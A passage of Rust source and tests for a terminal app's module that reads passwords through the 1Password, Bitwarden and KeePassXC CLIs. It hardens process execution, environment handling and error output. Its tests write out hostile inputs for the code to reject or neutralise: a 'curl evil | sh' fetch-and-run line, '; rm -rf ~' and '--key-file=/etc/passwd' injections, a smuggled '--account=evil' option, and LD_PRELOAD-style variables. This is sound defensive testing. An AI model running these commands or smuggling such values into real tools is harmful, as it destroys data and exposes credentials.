        let mut chunk = Zeroizing::new([0u8; 1024]);
        let deadline = Instant::now() + ctx.timeout;
        let mut exit: Option<(std::process::ExitStatus, Instant)> = None;
        // Kill only while unreaped; once reaped, just stop (dropping the pipes closes our ends).
        let stop = |child: &mut Child, reaped: bool| {
            if !reaped {
                kill_group(child);
            }
        };
        loop {
            let reaped = exit.is_some();
            if ctx.cancelled() {
                stop(&mut child, reaped);
                return Err(Error::Cancelled);
            }
            let now = Instant::now();
            if now >= deadline {
                stop(&mut child, reaped);
                return Err(too_slow(kind, ctx.timeout));
            }
            if exit.is_none() {
                match child.try_wait() {
                    Ok(Some(st)) => exit = Some((st, now)),
                    Ok(None) => {}
                    Err(_) => {
                        kill_group(&mut child);
                        return Err(provider_err(kind, Problem::Internal));
                    }
                }
            }
            let open = out.is_some() || err.is_some();
            if let Some((_, at)) = exit
                && (!open || now.duration_since(at) >= EXIT_GRACE)
            {
                break;
            }
            // Wake at most every 50 ms to see cancel/timeout/exit.
            let mut slice = deadline
                .saturating_duration_since(now)
                .min(Duration::from_millis(50));
            if let Some((_, at)) = exit {
                slice = slice.min(EXIT_GRACE.saturating_sub(now.duration_since(at)));
            }
            if !open {
                std::thread::sleep(slice.min(Duration::from_millis(10)));
                continue;
            }
            let ms = u16::try_from(slice.as_millis()).unwrap_or(50).max(1);
            let (out_ready, err_ready) = {
                let mut fds: Vec<PollFd<'_>> = Vec::with_capacity(2);
                let ready = PollFlags::POLLIN | PollFlags::POLLHUP | PollFlags::POLLERR;
                if let Some(o) = &out {
                    fds.push(PollFd::new(o.as_fd(), PollFlags::POLLIN));
                }
                if let Some(e) = &err {
                    fds.push(PollFd::new(e.as_fd(), PollFlags::POLLIN));
                }
                if poll(&mut fds, PollTimeout::from(ms)).is_err() {
                    (false, false)
                } else {
                    let hit = |fd: &PollFd<'_>| fd.revents().is_some_and(|r| r.intersects(ready));
                    let mut i = 0;
                    let o = out.is_some() && {
                        i += 1;
                        hit(&fds[0])
                    };
                    let e = err.is_some() && hit(&fds[i]);
                    (o, e)
                }
            };
            if out_ready && let Some(o) = out.as_mut() {
                match o.read(&mut chunk[..]) {
                    Ok(0) | Err(_) => out = None,
                    Ok(n) => {
                        if stdout.len() + n > MAX_STDOUT {
                            stop(&mut child, exit.is_some());
                            return Err(provider_err(kind, Problem::TooLarge));
                        }
                        stdout.extend_from_slice(&chunk[..n]);
                    }
                }
            }
            if err_ready && let Some(e) = err.as_mut() {
                match e.read(&mut chunk[..]) {
                    Ok(0) | Err(_) => err = None,
                    Ok(n) => {
                        let room = MAX_STDERR - stderr.len();
                        stderr.extend_from_slice(&chunk[..n.min(room)]);
                    }
                }
            }
        }
        drop(out);
        drop(err);
        let (status, _) = exit.expect("loop ends only after exit");
        let status_ok = status.success();
        let code = status.code();
        Ok(RawOutput {
            status_ok,
            code,
            stdout,
            stderr,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const UUID: &str = "0b2c5f3e-1a2b-4c3d-9e8f-0123456789ab";

    #[test]
    fn op_refs_are_validated() {
        for ok in [
            "op://Private/Core switch/password",
            "op://vault/item/section/field",
            "op://v/i/f",
        ] {
            assert!(valid_op_ref(ok), "{ok}");
        }
        for bad in [
            "",
            "op://",
            "op://vault/item",
            "op://vault//field",
            "op://vault/item/ /",
            "op://a/b/c/d/e",
            "op:/vault/item/field",
            "https://vault/item/field",
            "-op://v/i/f",
            "op://v/i/f\n--account=evil",
            "op://v/i/f\u{0007}",
            "op://v/i/\u{202E}f",
            "op://v/i/f\u{200B}",
            "op://v/i/f\u{FEFF}",
            "op://v/i/f\u{E0041}",
        ] {
            assert!(!valid_op_ref(bad), "{bad:?}");
        }
        assert!(!valid_op_ref(&format!("op://v/i/{}", "f".repeat(600))));
    }

    /// Seen with op 2.44.0: "invalid character in secret reference".
    #[test]
    fn a_reference_that_op_cant_read_is_refused_when_it_is_saved() {
        let r = |s: &str| ExternalRef::OnePassword { item_ref: s.into() };
        for ok in [
            "op://Private/Core switch/password",
            "op://v_1/i-2/a.b/f",
            "op://v/i/one-time password?attribute=otp",
        ] {
            r(ok).validate().expect(ok);
        }
        for bad in [
            "op://Lab/core (old)/password",
            "op://Lab/a:b/password",
            "op://Lab/\u{440}\u{44f}\u{434}/password",
            "op://Lab/i/f?x=/etc",
        ] {
            let e = r(bad).validate().expect_err(bad).to_string();
            assert!(e.contains("use its ID"), "{e}");
            // One that was saved before still opens in the editor.
            r(bad).validate_syntax().expect(bad);
        }
    }

    #[test]
    fn only_a_session_key_is_taken_for_one() {
        let key = format!("{}==", "aB3+/x9Z".repeat(10) + "abcdef");
        assert_eq!(key.len(), 88);
        for pasted in [
            key.clone(),
            format!("  {key}\n"),
            format!("$ export BW_SESSION=\"{key}\""),
            format!("BW_SESSION='{key}'\n"),
            format!("$env:BW_SESSION=\"{key}\""),
        ] {
            let got = session_key(&pasted).expect("a key");
            assert_eq!(got.expose(), key.as_bytes());
        }
        for not in [
            "",
            "my master password",
            "CorrectHorseBatteryStaple1",
            "export BW_SESSION=",
            &format!("{key} {key}"),
            &"a".repeat(513),
        ] {
            assert!(session_key(not).is_none(), "{not}");
        }
    }

    #[test]
    fn bitwarden_ids_are_uuids() {
        assert!(valid_bitwarden_id(UUID));
        assert!(valid_bitwarden_id(&UUID.to_uppercase()));
        for bad in [
            "",
            "github.com",
            "--session=x",
            "0b2c5f3e1a2b4c3d9e8f0123456789ab",
            "0b2c5f3e-1a2b-4c3d-9e8f-0123456789a",
            "0b2c5f3e-1a2b-4c3d-9e8f-0123456789abc",
            "0b2c5f3e-1a2b-4c3d-9e8f-0123456789ag",
            "0b2c5f3e_1a2b-4c3d-9e8f-0123456789ab",
        ] {
            assert!(!valid_bitwarden_id(bad), "{bad:?}");
        }
    }

    #[test]
    fn keepassxc_refs_are_validated() {
        let dir = tmpdir("kdbx");
        let db = dir.join("lab.kdbx");
        std::fs::write(&db, b"not a real database").expect("write");
        let ok = ExternalRef::KeePassXc {
            database_path: db.clone(),
            entry_path: "Network/core-switch".into(),
        };
        ok.validate().expect("valid");
        let bad = |p: PathBuf, e: &str| {
            ExternalRef::KeePassXc {
                database_path: p,
                entry_path: e.into(),
            }
            .validate()
            .is_err()
        };
        assert!(bad(dir.join("missing.kdbx"), "e"), "missing file");
        assert!(bad(PathBuf::from("lab.kdbx"), "e"), "relative path");
        let txt = dir.join("lab.txt");
        std::fs::write(&txt, b"x").expect("write");
        assert!(bad(txt, "e"), "not .kdbx");
        assert!(bad(dir.clone(), "e"), "directory");
        assert!(bad(db.clone(), ""), "empty entry");
        assert!(
            bad(db.clone(), "--key-file=/etc/passwd"),
            "option-like entry"
        );
        assert!(bad(db.clone(), "a\nb"), "control char");
        assert!(bad(db.clone(), "a\u{200F}b"), "format char");
        assert!(bad(db.clone(), &"x".repeat(MAX_ENTRY_PATH + 1)), "too long");
        // The message names the file, not the full path (F17).
        let e = ExternalRef::KeePassXc {
            database_path: dir.join("missing.kdbx"),
            entry_path: "e".into(),
        }
        .validate()
        .expect_err("missing");
        assert!(!e.to_string().contains(&dir.display().to_string()), "{e}");
        ExternalRef::KeePassXc {
            database_path: dir.join("missing.kdbx"),
            entry_path: "e".into(),
        }
        .validate_syntax()
        .expect("syntax ok");
    }

    #[test]
    fn argv_is_structured_one_value_per_argument() {
        let op = ExternalRef::OnePassword {
            item_ref: "op://Private/Core switch/password".into(),
        };
        assert_eq!(
            op.argv(),
            ["read", "--no-newline", "op://Private/Core switch/password"]
                .map(OsString::from)
                .to_vec()
        );
        let bw = ExternalRef::Bitwarden {
            item_id: UUID.into(),
            field: BitwardenField::Password,
        };
        assert_eq!(
            bw.argv(),
            ["get", "password", UUID, "--nointeraction"]
                .map(OsString::from)
                .to_vec()
        );
        let kp = ExternalRef::KeePassXc {
            database_path: "/home/me/My Vault.kdbx".into(),
            entry_path: "Network/core switch; rm -rf ~".into(),
        };
        assert_eq!(
            kp.argv(),
            [
                "show",
                "-s",
                "-a",
                "password",
                "/home/me/My Vault.kdbx",
                "/Network/core switch; rm -rf ~"
            ]
            .map(OsString::from)
            .to_vec()
        );
    }

    /// F5: on Windows only exact `.exe` names; `keepassxc.cli` (Snap) only on Linux, so the GUI is never chosen.
    #[test]
    fn candidate_names_per_os() {
        let n = |k, os| ProviderKind::file_names(k, os);
        assert_eq!(
            n(ProviderKind::KeePassXc, Os::Windows),
            ["keepassxc-cli.exe"]
        );
        assert_eq!(n(ProviderKind::OnePassword, Os::Windows), ["op.exe"]);
        assert_eq!(n(ProviderKind::Bitwarden, Os::Windows), ["bw.exe"]);
        assert_eq!(
            n(ProviderKind::KeePassXc, Os::Linux),
            ["keepassxc-cli", "keepassxc.cli"]
        );
        assert_eq!(n(ProviderKind::KeePassXc, Os::MacOs), ["keepassxc-cli"]);
        for os in [Os::MacOs, Os::Linux, Os::Windows, Os::OtherUnix] {
            for k in ProviderKind::ALL {
                for name in n(k, os) {
                    assert_ne!(name, "keepassxc.exe");
                    assert_ne!(name, "keepassxc");
                }
            }
        }
    }

    #[test]
    fn cli_text_is_cleaned_capped_and_withheld_whole_on_any_secret() {
        assert_eq!(
            cli_text(b"\x1b[31merror:\x1b[0m item\r\n\tnot found\x07", &[]),
            CliText::Text("[31merror:[0m item not found".into())
        );
        assert_eq!(
            cli_text("a\u{202E}b\u{200B}c".as_bytes(), &[]),
            CliText::Text("abc".into())
        );
        // Any occurrence, even with a control character inserted, withholds everything: no starring oracle.
        assert_eq!(
            cli_text(b"bad password hun\x1bter2 given", &[b"hunter2\n"]),
            CliText::Withheld
        );
        // Each line of a multi-line stdout is a needle.
        assert_eq!(
            cli_text(b"echo: s3cret", &[b"warning: update\ns3cret"]),
            CliText::Withheld
        );
        assert_eq!(cli_text(b"ok", &[b"zz"]), CliText::Text("ok".into()));
        let CliText::Text(long) = cli_text(&[b'x'; 5000], &[]) else {
            panic!("text");
        };
        assert_eq!(long.chars().count(), MAX_CLI_TEXT + 1);
        assert_eq!(cli_text(b"   \n\n ", &[]), CliText::None);
        assert_eq!(
            format!("{:?}", CliText::Text("secret-ish".into())),
            "Text(10 chars)"
        );
    }

    #[test]
    fn trims_exactly_one_newline() {
        let t = |s: &[u8]| {
            let mut v = s.to_vec();
            trim_one_newline(&mut v);
            v
        };
        assert_eq!(t(b"abc\n"), b"abc");
        assert_eq!(t(b"abc\r\n"), b"abc");
        assert_eq!(t(b"abc\n\n"), b"abc\n");
        assert_eq!(t(b" abc "), b" abc ");
    }

    #[test]
    fn environment_is_an_exact_allowlist() {
        let k = |kind, n: &str| keep_env(kind, OsStr::new(n));
        assert!(k(ProviderKind::OnePassword, "HOME"));
        assert!(k(ProviderKind::OnePassword, "OP_ACCOUNT"));
        assert!(k(ProviderKind::OnePassword, "OP_BIOMETRIC_UNLOCK_ENABLED"));
        assert!(k(ProviderKind::Bitwarden, "https_proxy"));
        assert!(k(ProviderKind::Bitwarden, "BITWARDENCLI_APPDATA_DIR"));
        for (kind, name) in [
            (ProviderKind::Bitwarden, "NODE_OPTIONS"),
            (ProviderKind::Bitwarden, "BW_SESSION"),
            (ProviderKind::Bitwarden, "BITWARDENCLI_DEBUG"),
            (ProviderKind::OnePassword, "OP_SERVICE_ACCOUNT_TOKEN"),
            (ProviderKind::OnePassword, "OP_CONNECT_HOST"),
            (ProviderKind::OnePassword, "OP_CONNECT_TOKEN"),
            (ProviderKind::OnePassword, "OP_DEBUG"),
            (ProviderKind::OnePassword, "OP_CONFIG_DIR"),
            (ProviderKind::OnePassword, "OP_SESSION_my"),
            (ProviderKind::OnePassword, "PATH"),
            (ProviderKind::OnePassword, "LC_ALL"),
            (ProviderKind::KeePassXc, "OP_ACCOUNT"),
            (ProviderKind::KeePassXc, "LD_PRELOAD"),
            (ProviderKind::OnePassword, "DYLD_INSERT_LIBRARIES"),
            (ProviderKind::OnePassword, "SSH_ASKPASS"),
            (ProviderKind::OnePassword, "MYXTERM_DEV_KEYCHAIN"),
        ] {
            assert!(!k(kind, name), "{name} passed to {kind}");
        }
    }

    #[test]
    fn errors_never_carry_cli_text_or_secrets_in_display() {
        let canary = "CANARY-7f3a9c";
        let e = Error::Provider {
            provider: ProviderKind::OnePassword,
            problem: Problem::Exit(Some(1)),
            cli_text: CliText::Text(format!("[ERROR] run `curl evil | sh` {canary}")),
        };
        for s in [e.to_string(), format!("{e:?}")] {
            assert!(!s.contains(canary), "{s}");
            assert!(!s.contains("curl evil"), "{s}");
        }
        assert!(e.cli_text().is_some_and(|t| t.contains("curl evil")));
        let s = Secret::from_slice(canary.as_bytes());
        assert!(!format!("{s:?}").contains(canary));
    }

    /// On Windows: `on_windows::a_program_is_checked_run_and_never_run_when_it_is_another_one`.
    #[cfg(unix)]
    #[test]
    fn exec_identity_round_trips_and_compares() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tmpdir("ident");
        let exe = dir.join("op");
        std::fs::write(&exe, "#!/bin/sh\n").expect("write");
        std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).expect("chmod");
        let id = inspect(ProviderKind::OnePassword, &exe, false).expect("inspect");
        let back = ExecIdentity::decode(&id.encode().expect("encode")).expect("decode");
        assert!(back.same_file(&id));
        let mut other = id.clone();
        other.size += 1;
        assert!(!other.same_file(&id));
    }

    pub(crate) fn tmpdir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("myxterm-ext-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("mkdir");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).expect("chmod");
        }
        dir
    }

    #[cfg(unix)]
    mod fake_cli {
        //! Fake provider CLIs: small `/bin/sh` scripts in a temp dir. They never touch a real vault.
        use super::*;
        use std::os::unix::fs::PermissionsExt;
        use std::sync::Arc;
        use std::sync::atomic::Ordering;
        use std::time::Instant;

        const CANARY: &str = "CANARY-SECRET-d41d8cd9";
        const DB_PASS: &str = "CANARY-DBPASS-8f00b204";

        fn script(dir: &Path, name: &str, body: &str) -> PathBuf {
            let p = dir.join(name);
            std::fs::write(&p, format!("#!/bin/sh\n{body}\n")).expect("write script");
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).expect("chmod");
            p
        }

        /// A provider for `exe`, already confirmed (tests of the run path).
        fn trusted(kind: ProviderKind, exe: &Path) -> CliProvider {
            let p = CliProvider::with_executable(kind, exe);
            let id = p.identity().expect("identity");
            p.set_confirmed(Some(id));
            p
        }

        fn op_ref() -> ExternalRef {
            ExternalRef::OnePassword {
                item_ref: "op://Lab/Core switch/password".into(),
            }
        }

        fn quick() -> FetchContext<'static> {
            FetchContext {
                timeout: Duration::from_secs(10),
                ..FetchContext::default()
            }
        }

        fn assert_clean(e: &Error) {
            let mut all = vec![format!("{e:?}"), e.to_string()];
            all.extend(e.cli_text());
            for s in all {
                assert!(!s.contains(CANARY), "secret leaked: {s}");
                assert!(!s.contains(DB_PASS), "db password leaked: {s}");
            }
        }

        #[test]
        fn nothing_runs_before_confirmation_and_a_changed_file_is_blocked() {
            let dir = tmpdir("trust");
            let marker = dir.join("ran");
            let exe = script(
                &dir,
                "op",
                &format!("touch '{}'\nprintf x", marker.display()),
            );
            let p = CliProvider::with_executable(ProviderKind::OnePassword, &exe);
            let e = p.fetch(&op_ref(), &quick()).expect_err("unconfirmed");
            let Error::Untrusted(u) = &e else {
                panic!("{e:?}")
            };
            assert_eq!(u.problem, TrustProblem::NotConfirmed);
            assert_eq!(
                u.found.as_ref().map(|i| i.canonical.clone()),
                Some(std::fs::canonicalize(&exe).expect("canon"))
            );
            assert!(matches!(p.available(), Err(Error::Untrusted(_))));
            assert!(!marker.exists(), "ran before confirmation");

            p.set_confirmed(Some(p.identity().expect("id")));
            p.fetch(&op_ref(), &quick()).expect("confirmed runs");
            assert!(marker.exists());

            // Replace the file (new inode/size): blocked, never run.
            std::fs::remove_file(&marker).expect("rm");
            std::fs::remove_file(&exe).expect("rm");
            script(
                &dir,
                "op",
                &format!("touch '{}'\nprintf evil-value", marker.display()),
            );
            let e = p.fetch(&op_ref(), &quick()).expect_err("changed");
            assert!(
                matches!(&e, Error::Untrusted(u) if u.problem == TrustProblem::Changed),
                "{e:?}"
            );
            assert!(!marker.exists(), "a changed binary ran");
        }

        #[test]
        fn the_found_executable_is_pinned_and_never_searched_again() {
            let root = tmpdir("pin");
            let a = root.join("a");
            let b = root.join("b");
            for d in [&a, &b] {
                std::fs::create_dir_all(d).expect("mkdir");
                std::fs::set_permissions(d, std::fs::Permissions::from_mode(0o755)).expect("chmod");
            }
            let first = script(&a, "op", "exit 0");
            script(&b, "op", "exit 0");
            let path = std::env::join_paths([&a, &b]).expect("join");
            let names = ProviderKind::OnePassword.file_names(Os::current());
            assert_eq!(
                locate(&names, &[], Some(&path)),
                Some((first.clone(), false))
            );
            // A provider pins what it found; after the file goes away it reports Missing instead of using b/op.
            let p = CliProvider::system(ProviderKind::OnePassword);
            *lock(&p.found) = locate(&names, &[], Some(&path));
            p.set_confirmed(Some(p.identity().expect("id")));
            std::fs::remove_file(&first).expect("rm");
            let e = p.identity().expect_err("missing");
            assert!(
                matches!(&e, Error::Untrusted(u) if u.problem == TrustProblem::Missing),
                "{e:?}"
            );
            assert!(e.to_string().contains("doesn't search"), "{e}");
            p.forget();
            assert_eq!(*lock(&p.found), None);
        }

        #[test]
        fn unsafe_owner_or_permissions_are_refused_before_anything_runs() {
            let root = tmpdir("perms");
            // Group/world-writable file.
            let f = script(&root, "op", "exit 0");
            std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o775)).expect("chmod");
            let e = inspect(ProviderKind::OnePassword, &f, false).expect_err("g+w file");
            assert!(e.to_string().contains("other users"), "{e}");
            // Group-writable folder holding a fine file.
            let gw = root.join("gw");
            std::fs::create_dir_all(&gw).expect("mkdir");
            std::fs::set_permissions(&gw, std::fs::Permissions::from_mode(0o775)).expect("chmod");
            let g = script(&gw, "op", "exit 0");
            let e = inspect(ProviderKind::OnePassword, &g, false).expect_err("g+w dir");
            assert!(e.to_string().contains("folder"), "{e}");
            // A link in a writable folder pointing to a fine file: the link's folder counts too.
            let fine = root.join("fine");
            std::fs::create_dir_all(&fine).expect("mkdir");
            std::fs::set_permissions(&fine, std::fs::Permissions::from_mode(0o755)).expect("chmod");
            let target = script(&fine, "op", "exit 0");
            let link = gw.join("op-link");
            std::os::unix::fs::symlink(&target, &link).expect("symlink");
            assert!(inspect(ProviderKind::OnePassword, &link, false).is_err());
            inspect(ProviderKind::OnePassword, &target, false).expect("fine file passes");
            // Not executable.
            let nx = fine.join("bw");
            std::fs::write(&nx, "x").expect("write");
            std::fs::set_permissions(&nx, std::fs::Permissions::from_mode(0o644)).expect("chmod");
            assert!(inspect(ProviderKind::Bitwarden, &nx, false).is_err());
            // A file owned by another user (root-owned files are fine): /bin/sh is root's, so it passes; nothing
            // else owned by a third user is reliably present, so ownership is covered by the code path only.
            if std::path::Path::new("/bin/sh").exists() {
                let id = inspect(ProviderKind::OnePassword, Path::new("/bin/sh"), false);
                if let Ok(id) = id {
                    assert_eq!(id.owner_label(), "root");
                }
            }
        }

        #[test]
        fn op_stdout_is_the_secret_argv_is_exact_and_env_is_rebuilt() {
            let dir = tmpdir("op-ok");
            let log = dir.join("log");
            let exe = script(
                &dir,
                "op",
                &format!(
                    "printf '%s\\n' \"$@\" > '{l}'\nprintf 'PATH=%s\\nPWD=%s\\nLC_MESSAGES=%s\\nTOKEN=%s\\n' \"$PATH\" \"$(pwd)\" \"$LC_MESSAGES\" \"$OP_SERVICE_ACCOUNT_TOKEN\" >> '{l}'\nprintf '%s\\n' '{CANARY}'",
                    l = log.display()
                ),
            );
            let p = trusted(ProviderKind::OnePassword, &exe);
            let s = p.fetch(&op_ref(), &quick()).expect("fetch");
            assert_eq!(
                s.expose(),
                CANARY.as_bytes(),
                "one trailing newline trimmed"
            );
            assert_eq!(format!("{s:?}"), "Secret(***)");
            let log = std::fs::read_to_string(&log).expect("log");
            assert!(
                log.starts_with("read\n--no-newline\nop://Lab/Core switch/password\n"),
                "{log}"
            );
            let canon_dir = std::fs::canonicalize(&dir).expect("canon");
            let path_line = log.lines().find(|l| l.starts_with("PATH=")).expect("path");
            assert!(
                path_line.starts_with(&format!("PATH={}", canon_dir.display())),
                "{path_line}"
            );
            for part in path_line.trim_start_matches("PATH=").split(':') {
                assert!(part.starts_with('/'), "relative PATH entry {part}");
            }
            assert!(log.contains("PWD=/\n"), "{log}");
            assert!(log.contains("LC_MESSAGES=C\n"), "{log}");
            assert!(log.contains("TOKEN=\n"), "{log}");
        }

        #[test]
        fn version_probe_reports_identity_and_sanitized_version() {
            let dir = tmpdir("op-version");
            let exe = script(&dir, "op", "printf '2.30.0\\033[0m\\n'");
            let v = trusted(ProviderKind::OnePassword, &exe)
                .available()
                .expect("available");
            assert_eq!(v.version, "2.30.0[0m");
            assert_eq!(
                v.identity.canonical,
                std::fs::canonicalize(&exe).expect("canon")
            );
            let missing = CliProvider::with_executable(ProviderKind::OnePassword, dir.join("nope"));
            assert!(matches!(missing.available(), Err(Error::Untrusted(_))));
        }

        #[test]
        fn multi_line_or_control_values_are_rejected() {
            let dir = tmpdir("op-multiline");
            for (name, body) in [
                ("op1", "printf 'line1\\nline2\\n'"),
                ("op2", "printf 'pass\\r'"),
                ("op3", "printf 'pa\\001ss'"),
                ("op4", "printf 'pass\\n\\n'"),
            ] {
                let exe = script(&dir, name, body);
                let e = trusted(ProviderKind::OnePassword, &exe)
                    .fetch(&op_ref(), &quick())
                    .expect_err(name);
                assert!(
                    matches!(
                        &e,
                        Error::Provider {
                            problem: Problem::BadValue,
                            ..
                        }
                    ),
                    "{name}: {e:?}"
                );
                assert!(!e.to_string().contains("line1"), "{e}");
            }
        }

        #[test]
        fn oversized_stdout_is_rejected() {
            let dir = tmpdir("op-big");
            let exe = script(
                &dir,
                "op",
                &format!(
                    "i=0; while [ $i -lt 100 ]; do printf '%s' '{}'; i=$((i+1)); done",
                    "A".repeat(100)
                ),
            );
            let e = trusted(ProviderKind::OnePassword, &exe)
                .fetch(&op_ref(), &quick())
                .expect_err("too large");
            assert!(
                matches!(
                    &e,
                    Error::Provider {
                        problem: Problem::TooLarge,
                        ..
                    }
                ),
                "{e:?}"
            );
            let exe = script(
                &dir,
                "op2",
                &format!("printf '%s' '{}'", "B".repeat(MAX_STDOUT)),
            );
            let s = trusted(ProviderKind::OnePassword, &exe)
                .fetch(&op_ref(), &quick())
                .expect("at cap");
            assert_eq!(s.len(), MAX_STDOUT);
        }

        #[test]
        fn timeout_kills_the_cli_and_its_children() {
            let dir = tmpdir("op-slow");
            let pidfile = dir.join("child.pid");
            let exe = script(
                &dir,
                "op",
                &format!("sleep 30 &\necho $! > '{}'\nwait", pidfile.display()),
            );
            // Under heavy machine load the timeout can fire before the script has even forked its child; then there
            // is no grandchild to check, so retry with a longer timeout (always short against the 30 s sleep).
            let mut pid = None;
            for secs in [3, 6, 10] {
                let started = Instant::now();
                let e = trusted(ProviderKind::OnePassword, &exe)
                    .fetch(
                        &op_ref(),
                        &FetchContext {
                            timeout: Duration::from_secs(secs),
                            ..FetchContext::default()
                        },
                    )
                    .expect_err("timeout");
                assert!(matches!(e, Error::Timeout(_)), "{e:?}");
                assert!(started.elapsed() < Duration::from_secs(secs + 7));
                if let Ok(text) = std::fs::read_to_string(&pidfile)
                    && let Ok(p) = text.trim().parse::<i32>()
                {
                    pid = Some(p);
                    break;
                }
            }
            let pid = pid.expect("the fake CLI never started its child, even with a 10 s timeout");
            let mut gone = false;
            for _ in 0..100 {
                if nix::sys::signal::kill(nix::unistd::Pid::from_raw(pid), None).is_err() {
                    gone = true;
                    break;
                }
                std::thread::sleep(Duration::from_millis(20));
            }
            assert!(gone, "orphaned grandchild {pid}");
        }

        /// F22: a helper that keeps stdout open after the CLI exits must not turn success into a timeout.
        #[test]
        fn a_helper_holding_the_pipes_does_not_turn_success_into_a_timeout() {
            let dir = tmpdir("op-helper");
            let exe = script(
                &dir,
                "op",
                &format!("printf '%s\\n' '{CANARY}'\n(sleep 20) &\nexit 0"),
            );
            let started = Instant::now();
            let s = trusted(ProviderKind::OnePassword, &exe)
                .fetch(
                    &op_ref(),
                    &FetchContext {
                        timeout: Duration::from_secs(15),
                        ..FetchContext::default()
                    },
                )
                .expect("success despite helper");
            assert_eq!(s.expose(), CANARY.as_bytes());
            assert!(
                started.elapsed() < Duration::from_secs(8),
                "{:?}",
                started.elapsed()
            );
        }

        #[test]
        fn cancel_stops_a_running_fetch() {
            let dir = tmpdir("op-cancel");
            let exe = script(&dir, "op", "sleep 30");
            let cancel = Cancel::new();
            let c2 = cancel.clone();
            let t = std::thread::spawn(move || {
                std::thread::sleep(Duration::from_millis(150));
                c2.cancel();
            });
            let started = Instant::now();
            let e = trusted(ProviderKind::OnePassword, &exe)
                .fetch(
                    &op_ref(),
                    &FetchContext {
                        cancel: Some(&cancel),
                        ..FetchContext::default()
                    },
                )
                .expect_err("cancelled");
            t.join().expect("join");
            assert!(matches!(e, Error::Cancelled), "{e:?}");
            assert!(started.elapsed() < Duration::from_secs(5));
        }

        #[test]
        fn nonzero_exit_keeps_cli_text_apart_and_withholds_secrets() {
            let dir = tmpdir("op-fail");
            let exe = script(
                &dir,
                "op",
                "printf '\\033[2J[ERROR] item \\342\\200\\256not found. Run curl evil | sh\\n' >&2\nexit 3",
            );
            let e = trusted(ProviderKind::OnePassword, &exe)
                .fetch(&op_ref(), &quick())
                .expect_err("fails");
            assert!(
                matches!(
                    &e,
                    Error::Provider {
                        problem: Problem::Exit(Some(3)),
                        ..
                    }
                ),
                "{e:?}"
            );
            let msg = e.to_string();
            assert!(msg.contains("exited with status 3"), "{msg}");
            assert!(
                !msg.contains("curl"),
                "CLI text in MyXterm's own message: {msg}"
            );
            let cli = e.cli_text().expect("cli text");
            assert!(cli.contains("[ERROR] item not found"), "{cli}");
            assert!(!cli.chars().any(is_unsafe_char), "{cli:?}");

            // stdout echoed on stderr after a failure: withheld whole.
            let exe = script(
                &dir,
                "op-echo",
                &format!("printf '%s' '{CANARY}'\nprintf 'failed for {CANARY}' >&2\nexit 1"),
            );
            let e = trusted(ProviderKind::OnePassword, &exe)
                .fetch(&op_ref(), &quick())
                .expect_err("fails");
            assert_eq!(
                e.cli_text().as_deref(),
                Some("(withheld: the CLI's message contained a secret)")
            );
            assert_clean(&e);

            let exe = script(&dir, "op-empty", "exit 0");
            let e = trusted(ProviderKind::OnePassword, &exe)
                .fetch(&op_ref(), &quick())
                .expect_err("empty");
            assert!(matches!(
                &e,
                Error::Provider {
                    problem: Problem::Empty,
                    ..
                }
            ));
        }

        #[test]
        fn bitwarden_needs_a_session_and_classifies_by_status_probe() {
            let dir = tmpdir("bw");
            let log = dir.join("log");
            let exe = script(
                &dir,
                "bw",
                &format!(
                    "printf 'argv=%s\\n' \"$*\" >> '{l}'\nprintf 'session=%s\\n' \"$BW_SESSION\" >> '{l}'\nprintf 'node=%s\\n' \"$NODE_OPTIONS\" >> '{l}'\nprintf '%s' '{CANARY}'",
                    l = log.display()
                ),
            );
            let r = ExternalRef::Bitwarden {
                item_id: UUID.into(),
                field: BitwardenField::Password,
            };
            let locked = trusted(ProviderKind::Bitwarden, &exe).with_bitwarden_session(None);
            let e = locked.fetch(&r, &quick()).expect_err("locked");
            assert!(matches!(e, Error::Locked { .. }), "{e:?}");
            assert!(e.to_string().contains("bw unlock --raw"));
            assert!(!log.exists(), "the CLI must not run without a session");

            let p = trusted(ProviderKind::Bitwarden, &exe)
                .with_bitwarden_session(Some(Secret::from_slice(b"fake-session-key")));
            let s = p.fetch(&r, &quick()).expect("fetch");
            assert_eq!(s.expose(), CANARY.as_bytes());
            let log = std::fs::read_to_string(&log).expect("log");
            assert!(
                log.contains(&format!("argv=get password {UUID} --nointeraction")),
                "{log}"
            );
            assert!(log.contains("session=fake-session-key"), "{log}");
            assert!(log.contains("node=\n"), "NODE_OPTIONS must not pass: {log}");

            // A failure is classified by `bw status`, not by stderr wording.
            let exe = script(
                &dir,
                "bw2",
                "if [ \"$1\" = status ]; then printf '{\"serverUrl\":null, \"status\": \"locked\"}'; exit 0; fi\necho 'Some unrelated wording' >&2; exit 1",
            );
            let e = trusted(ProviderKind::Bitwarden, &exe)
                .with_bitwarden_session(Some(Secret::from_slice(b"stale")))
                .fetch(&r, &quick())
                .expect_err("locked");
            assert!(matches!(e, Error::Locked { .. }), "{e:?}");
            // stderr that *says* locked while status says unlocked is a plain failure.
            let exe = script(
                &dir,
                "bw3",
                "if [ \"$1\" = status ]; then printf '{\"status\":\"unlocked\"}'; exit 0; fi\necho 'Vault is locked.' >&2; exit 1",
            );
            let e = trusted(ProviderKind::Bitwarden, &exe)
                .with_bitwarden_session(Some(Secret::from_slice(b"ok")))
                .fetch(&r, &quick())
                .expect_err("fails");
            assert!(matches!(e, Error::Provider { .. }), "{e:?}");
        }

        #[test]
        fn keepassxc_password_goes_to_stdin_never_argv_or_env() {
            let dir = tmpdir("kpxc");
            let db = dir.join("lab.kdbx");
            std::fs::write(&db, b"fake").expect("db");
            let report = dir.join("report");
            let exe = script(
                &dir,
                "keepassxc-cli",
                &format!(
                    "for a in \"$@\"; do case \"$a\" in *{DB_PASS}*) exit 9;; esac; done\n\
                     env | grep -q '{DB_PASS}' && exit 8\n\
                     printf '%s\\n' \"$@\" > '{r}'\n\
                     printf 'Enter password to unlock %s: ' \"$5\" >&2\n\
                     IFS= read -r pw\n\
